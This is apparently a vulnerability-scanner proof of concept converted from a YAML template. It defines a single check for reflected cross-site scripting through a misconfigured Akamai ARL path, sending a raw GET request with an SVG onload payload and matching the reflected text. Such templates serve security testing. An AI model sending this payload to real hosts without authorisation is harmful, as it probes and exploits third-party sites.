# -*- coding: utf-8 -*-
# POC: Akamai ARL Misconfig  [severity: high]
# 源文件: 59 - T24.yml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'Akamai-ARL-Misconfig',
 'info': {'name': 'Akamai ARL Misconfig',
          'author': 'hacktifycs',
          'severity': 'high',
          'description': 'An adversary can perform a XSS by exploiting Akamai ARL',
          'reference': 'unknown',
          'tags': 'xss'},
 'requests': [{'raw': ['GET '
                       '/7/0/33/1d/www.citysearch.com/search?what=x&where=place"><svg+onload=confirm(%27xss%27)> '
                       'HTTP/1.1\n'
                       'Host: {{Hostname}}\n'
                       'Accept-Language: en\n'
                       'Connection: close\n'],
               'matchers': [{'type': 'word', 'words': ['xss', 'Citysearch'], 'condition': 'and'}]}]}
